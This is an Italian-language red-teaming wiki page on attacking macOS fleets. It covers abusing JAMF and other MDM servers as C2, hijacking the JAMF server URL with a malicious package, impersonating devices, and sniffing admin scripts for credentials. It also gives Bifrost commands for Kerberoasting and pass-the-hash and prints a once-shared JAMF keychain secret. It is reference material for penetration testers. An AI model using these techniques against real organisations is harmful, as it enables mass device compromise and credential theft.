# <span class="translation-source-anchor" id="macos-red-teaming"></span>Red teaming su macOS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="abusing-mdms"></span>Abuso degli MDM

- JAMF Pro: `jamf checkJSSConnection`
- Kandji

Se riesci a **compromettere le credenziali di amministratore** per accedere alla piattaforma di gestione, potresti **compromettere potenzialmente tutti i computer** distribuendo il tuo malware sui dispositivi.

Per attività di red teaming in ambienti macOS è fortemente consigliabile capire come funzionano gli MDM:


{{#ref}}
macos-mdm/
{{#endref}}

### <span class="translation-source-anchor" id="using-mdm-as-a-c2"></span>Usare l’MDM come C2

Un MDM può installare, consultare o rimuovere profili, installare applicazioni, creare account di amministratore locali, impostare la password del firmware e modificare la chiave FileVault...

Per gestire un MDM autonomamente, devi **far firmare il tuo CSR da un fornitore**, cosa che potresti provare a ottenere con [**https://mdmcert.download/**](https://mdmcert.download/). Per gestire un MDM autonomamente per dispositivi Apple puoi usare [**MicroMDM**](https://github.com/micromdm/micromdm).

L’iscrizione all’MDM **non** rende automaticamente attendibile come CA il certificato TLS del server di gestione, né concede un’identità di firma delle app. Se il server usa una CA privata, i relativi certificati radice e intermedi devono essere forniti nel profilo di iscrizione o in un profilo di attendibilità separato. L’identità client usata per l’autenticazione MDM è un certificato diverso.<sup>[[7]](#references)</sup>

Un profilo di iscrizione MDM scaricato (`.mobileconfig`) deve essere aperto e approvato in **Impostazioni di Sistema → Generali → Gestione dispositivo**. Inserirlo semplicemente in un `.pkg` installato come root o in uno ZIP aperto con Safari non iscrive automaticamente un Mac attuale all’MDM. Vedi [comportamento dei profili di configurazione](../macos-auto-start-locations.md#configuration-profiles-mobileconfig).<sup>[[8]](#references)</sup>

L’iscrizione automatica dei dispositivi durante Assistente configurazione segue un flusso separato. Per i diversi prerequisiti, vedi [iscrizione fraudolenta di un dispositivo appartenente a un’altra organizzazione](macos-mdm/enrolling-devices-in-other-organisations.md).<sup>[[9]](#references)</sup>

L’**agente Orthrus di Mythic** usa questa tecnica.

### <span class="translation-source-anchor" id="deploying-a-package-through-a-controlled-mdm"></span>Distribuire un pacchetto tramite un MDM sotto il proprio controllo

Su un **Mac supervisionato con macOS 26 o versioni successive**, il controllo del servizio MDM consente una dichiarazione `com.apple.configuration.package` nell’ambito di sistema.<sup>[[10]](#references)</sup> Il pacchetto deve avere una firma verificabile dal dispositivo, ma la sua app non richiede una firma Developer ID separata: Gatekeeper non controlla le app installate tramite la gestione dei dispositivi.<sup>[[11]](#references)</sup> Un certificato TLS attendibile del server, da solo, non fornisce all’ operatore la chiave privata né l’uso di firma necessari per firmare il pacchetto.<sup>[[11]](#references)[[12]](#references)</sup>

Crea un pacchetto di test firmato, calcolane il digest e pubblica sia il pacchetto sia un plist `ManifestURL` tramite HTTPS. Il manifest deve includere una risorsa `software-package` con il relativo URL e hash SHA-256, oltre a un `bundle-identifier` e un `bundle-version` univoci.<sup>[[11]](#references)</sup> Invia quindi una dichiarazione del pacchetto con l’URL del manifest e imposta `InstallBehavior.Install` su `Required`; controlla l’elemento di stato `package.list` per verificare l’installazione o eventuali errori.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
pkgbuild --component ./Test.app --install-location /Applications --sign "Package Signing Certificate" ./Test.pkg
shasum -a 256 ./Test.pkg
```

Una dichiarazione minima di installazione obbligatoria, inviata tramite il servizio MDM, è simile a questa (sostituisci l'URL e entrambi gli UUID).<sup>[[10]](#references)</sup>

```json
{
  "Type": "com.apple.configuration.package",
  "Identifier": "11111111-1111-4111-8111-111111111111",
  "ServerToken": "22222222-2222-4222-8222-222222222222",
  "Payload": {
    "ManifestURL": "https://mdm.example.org/TestPackage.plist",
    "InstallBehavior": {"Install": "Required"}
  }
}
```

### <span class="translation-source-anchor" id="abusing-jamf-pro"></span>Abuso di JAMF PRO

JAMF può eseguire **script personalizzati** (script sviluppati dall'amministratore di sistema), **payload nativi** (creazione di account locali, impostazione della password EFI, monitoraggio di file/processi...) e **MDM** (configurazioni dei dispositivi, certificati dei dispositivi...).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="jamf-self-enrolment"></span>Autoregistrazione JAMF

Vai a una pagina come `https://<company-name>.jamfcloud.com/enroll/` per verificare se l'**autoregistrazione è abilitata**. In tal caso, potrebbe **richiedere le credenziali per accedere**.

Puoi usare lo script [**JamfSniper.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfSniper.py) per eseguire un attacco di password spraying.

Inoltre, dopo aver trovato credenziali valide, potresti riuscire a forzare le password di altri nomi utente con il modulo seguente:

![Abuso di JAMF PRO - Autoregistrazione JAMF: inoltre, dopo aver trovato credenziali valide, potresti riuscire a forzare le password di altri nomi utente con il modulo seguente](<../../images/image (107).png>)

#### <span class="translation-source-anchor" id="jamf-device-authentication"></span>Autenticazione dei dispositivi JAMF

<figure><img src="../../images/image (167).png" alt=""><figcaption></figcaption></figure>

Il binario **`jamf`** conteneva il segreto per aprire il portachiavi che, al momento della scoperta, era **condiviso** da tutti ed era: **`jk23ucnq91jfu9aj`**.<sup>[[5]](#references)</sup>\
Inoltre, jamf **persiste** come **LaunchDaemon** in **`/Library/LaunchAgents/com.jamf.management.agent.plist`**

#### <span class="translation-source-anchor" id="jamf-device-takeover"></span>Acquisizione del controllo dei dispositivi JAMF

L'**URL** **JSS** (Jamf Software Server) che **`jamf`** utilizzerà si trova in **`/Library/Preferences/com.jamfsoftware.jamf.plist`**.\
Questo file contiene essenzialmente l'URL:

```bash
plutil -convert xml1 -o - /Library/Preferences/com.jamfsoftware.jamf.plist

[...]
	<key>is_virtual_machine</key>
	<false/>
	<key>jss_url</key>
	<string>https://subdomain-company.jamfcloud.com/</string>
	<key>last_management_framework_change_id</key>
	<integer>4</integer>
[...]
```

Un aggressore potrebbe quindi distribuire un pacchetto malevolo (`pkg`) che **sovrascrive questo file** al momento dell'installazione, impostando l'**URL su un listener C2 di Mythic proveniente da un agente Typhon** , così da poter abusare di JAMF come C2.

```bash
# After changing the URL you could wait for it to be reloaded or execute:
sudo jamf policy -id 0

# TODO: There is an ID, maybe it's possible to have the real jamf connection and another one to the C2
```

#### <span class="translation-source-anchor" id="jamf-impersonation"></span>Impersonificazione JAMF

Per **impersonare la comunicazione** tra un dispositivo e JMF servono:

- L'**UUID** del dispositivo: `ioreg -d2 -c IOPlatformExpertDevice | awk -F" '/IOPlatformUUID/{print $(NF-1)}'`
- Il **portachiavi JAMF** da: `/Library/Application\ Support/Jamf/JAMF.keychain`, che contiene il certificato del dispositivo

Con queste informazioni, **crea una VM** con l'**UUID** hardware **rubato** e con **SIP disabilitato**, distribuisci il **portachiavi JAMF** , **aggancia** l'**agente** Jamf e sottrai le sue informazioni.

#### <span class="translation-source-anchor" id="secrets-stealing"></span>Furto di segreti

<figure><img src="../../images/image (1025).png" alt=""><figcaption><p>a</p></figcaption></figure>

Puoi anche monitorare il percorso `/Library/Application Support/Jamf/tmp/` alla ricerca degli **script personalizzati** che gli amministratori potrebbero voler eseguire tramite Jamf, poiché vengono **collocati qui, eseguiti e rimossi**. Questi script **potrebbero contenere credenziali**.

Tuttavia, **le credenziali** potrebbero essere passate a questi script come **parametri**, quindi sarebbe necessario monitorare `ps aux | grep -i jamf` (anche senza essere root).

Lo script [**JamfExplorer.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfExplorer.py) può rilevare l'aggiunta di nuovi file e i nuovi argomenti dei processi.

### <span class="translation-source-anchor" id="macos-remote-access"></span>Accesso remoto a macOS

E anche alcuni **protocolli** di **rete** «speciali» di **macOS** :


{{#ref}}
../macos-security-and-privilege-escalation/macos-protocols.md
{{#endref}}

## Active Directory

In alcuni casi potresti scoprire che il **computer macOS è connesso a un AD**. In questo scenario, dovresti provare a **enumerare** Active Directory come sei abituato a fare. Puoi trovare **aiuto** nelle pagine seguenti:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}


{{#ref}}
../../windows-hardening/active-directory-methodology/
{{#endref}}


{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/
{{#endref}}

Un **tool locale per macOS** che potrebbe esserti utile è `dscl`:

```bash
dscl "/Active Directory/[Domain]/All Domains" ls /
```

Esistono anche alcuni strumenti pensati per macOS che enumerano automaticamente AD e consentono di interagire con Kerberos:

- [**Machound**](https://github.com/XMCyber/MacHound): MacHound è un'estensione dello strumento di auditing Bloodhound che consente di raccogliere e importare nel database le relazioni di Active Directory dagli host macOS.<sup>[[2]](#references)</sup>
- [**Bifrost**](https://github.com/its-a-feature/bifrost): Bifrost è un progetto Objective-C progettato per interagire con le API Heimdal krb5 su macOS. L'obiettivo del progetto è consentire test di sicurezza più efficaci su Kerberos nei dispositivi macOS, utilizzando API native senza richiedere altri framework o pacchetti sul sistema di destinazione.
- [**Orchard**](https://github.com/its-a-feature/Orchard): strumento JavaScript for Automation (JXA) per enumerare Active Directory.

### <span class="translation-source-anchor" id="domain-information"></span>Informazioni sul dominio

```bash
echo show com.apple.opendirectoryd.ActiveDirectory | scutil
```

### <span class="translation-source-anchor" id="users"></span>Utenti

Esistono tre tipi di utenti macOS:

- **Utenti locali** — Gestiti dal servizio OpenDirectory locale, non sono in alcun modo connessi ad Active Directory.
- **Utenti di rete** — Utenti volatili di Active Directory che devono connettersi al server DC per autenticarsi.
- **Utenti mobili** — Utenti di Active Directory con una copia locale di backup delle proprie credenziali e dei propri file.

Le informazioni locali su utenti e gruppi sono memorizzate nella cartella _/var/db/dslocal/nodes/Default._\
Ad esempio, le informazioni sull'utente chiamato _mark_ sono memorizzate in _/var/db/dslocal/nodes/Default/users/mark.plist_ , mentre quelle sul gruppo _admin_ si trovano in _/var/db/dslocal/nodes/Default/groups/admin.plist_.

Oltre a usare gli archi HasSession e AdminTo, **MacHound aggiunge tre nuovi archi** al database Bloodhound:<sup>[[2]](#references)</sup>

- **CanSSH** - entità autorizzata a connettersi all'host tramite SSH
- **CanVNC** - entità autorizzata a connettersi all'host tramite VNC
- **CanAE** - entità autorizzata a eseguire script AppleEvent sull'host

```bash
#User enumeration
dscl . ls /Users
dscl . read /Users/[username]
dscl "/Active Directory/TEST/All Domains" ls /Users
dscl "/Active Directory/TEST/All Domains" read /Users/[username]
dscacheutil -q user

#Computer enumeration
dscl "/Active Directory/TEST/All Domains" ls /Computers
dscl "/Active Directory/TEST/All Domains" read "/Computers/[compname]$"

#Group enumeration
dscl . ls /Groups
dscl . read "/Groups/[groupname]"
dscl "/Active Directory/TEST/All Domains" ls /Groups
dscl "/Active Directory/TEST/All Domains" read "/Groups/[groupname]"

#Domain Information
dsconfigad -show
```

Ulteriori informazioni in [https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)<sup>[[3]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="computer-password"></span>Password di Computer$

Ottieni le password usando:

```bash
bifrost --action askhash --username [name] --password [password] --domain [domain]
```

È possibile accedere alla password di **`Computer$`** nel portachiavi di sistema.

### <span class="translation-source-anchor" id="over-pass-the-hash"></span>Oltrepassare l'hash

Ottieni un TGT per un utente e un servizio specifici:

```bash
bifrost --action asktgt --username [user] --domain [domain.com] \
       --hash [hash] --enctype [enctype] --keytab [/path/to/keytab]
```

Una volta ottenuto il TGT, è possibile iniettarlo nella sessione corrente con:

```bash
bifrost --action asktgt --username test_lab_admin \
       --hash CF59D3256B62EE655F6430B0F80701EE05A0885B8B52E9C2480154AFA62E78 \
       --enctype aes256 --domain test.lab.local
```

### Kerberoasting

```bash
bifrost --action asktgs --spn [service] --domain [domain.com] \
       --username [user] --hash [hash] --enctype [enctype]
```

Con i ticket di servizio ottenuti è possibile provare ad accedere alle condivisioni su altri computer:

```bash
smbutil view //computer.fqdn
mount -t smbfs //server/folder /local/mount/point
```

## <span class="translation-source-anchor" id="accessing-the-keychain"></span>Accesso al portachiavi

È molto probabile che il portachiavi contenga informazioni sensibili che, se accessibili senza generare una richiesta, potrebbero aiutare a far progredire un'esercitazione di red team:


{{#ref}}
macos-keychain.md
{{#endref}}

## <span class="translation-source-anchor" id="external-services"></span>Servizi esterni

Il red teaming su macOS è diverso dal normale red teaming su Windows, poiché di solito **macOS è integrato direttamente con diverse piattaforme esterne**. Una configurazione comune di macOS prevede l'accesso al computer usando **credenziali sincronizzate con OneLogin e l'accesso a diversi servizi esterni** (come GitHub, AWS...) tramite OneLogin.

## <span class="translation-source-anchor" id="misc-red-team-techniques"></span>Tecniche varie di red team

### Safari

Quando si scarica un file in Safari, se è un file «sicuro», viene **aperto automaticamente**. Ad esempio, se **scarichi un file zip**, questo viene decompresso automaticamente:<sup>[[1]](#references)</sup>

<figure><img src="../../images/image (226).png" alt=""><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [A raccogliere mele: red teaming degli ambienti macOS nel 2021 - Cedric Owens (DEF CON 29)](https://www.youtube.com/watch?v=IiMladUbL6E)
- [2] [Presentazione di MacHound: una soluzione agli attacchi basati su Active Directory in macOS](https://medium.com/xm-cyber/introducing-machound-a-solution-to-macos-active-directory-based-attacks-2a425f0a22b6)
- [3] [è una funzionalità - Comandi per l'enumerazione del dominio (equivalenti di dscl / net / ldapsearch)](https://gist.github.com/its-a-feature/1a34f597fb30985a2742bb16116e74e0)
- [4] [Passa al lato oscuro, abbiamo le mele: rendere malvagia la gestione di macOS](https://www.youtube.com/watch?v=pOQOh07eMxY)
- [5] [OBTS v3.0: «La prospettiva di un aggressore sulle configurazioni Jamf» - Luke Roberts / Calum Hall](https://www.youtube.com/watch?v=ju1IYWUv4ZA)
- [6] [Individuazione di Active Directory con un Mac - è una funzionalità](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)
- [7] [Apple — Gestione dei certificati per i servizi di gestione dei dispositivi e per i dispositivi](https://developer.apple.com/documentation/devicemanagement/managing-certificates-for-device-management-services-and-devices)
- [8] [Apple — Usare i profili di configurazione su Mac](https://support.apple.com/en-gb/guide/mac-help/mh35561/mac)
- [9] [Apple — Distribuire i profili di registrazione della gestione dei dispositivi](https://developer.apple.com/documentation/devicemanagement/deploying-device-management-enrollment-profiles)
- [10] [Apple — Dichiarazione del pacchetto](https://developer.apple.com/documentation/devicemanagement/package)
- [11] [Apple — Installazione dei pacchetti](https://developer.apple.com/documentation/devicemanagement/installing-packages)
- [12] [Apple — Identità](https://developer.apple.com/documentation/security/identities)
{{#include ../../banners/hacktricks-training.md}}
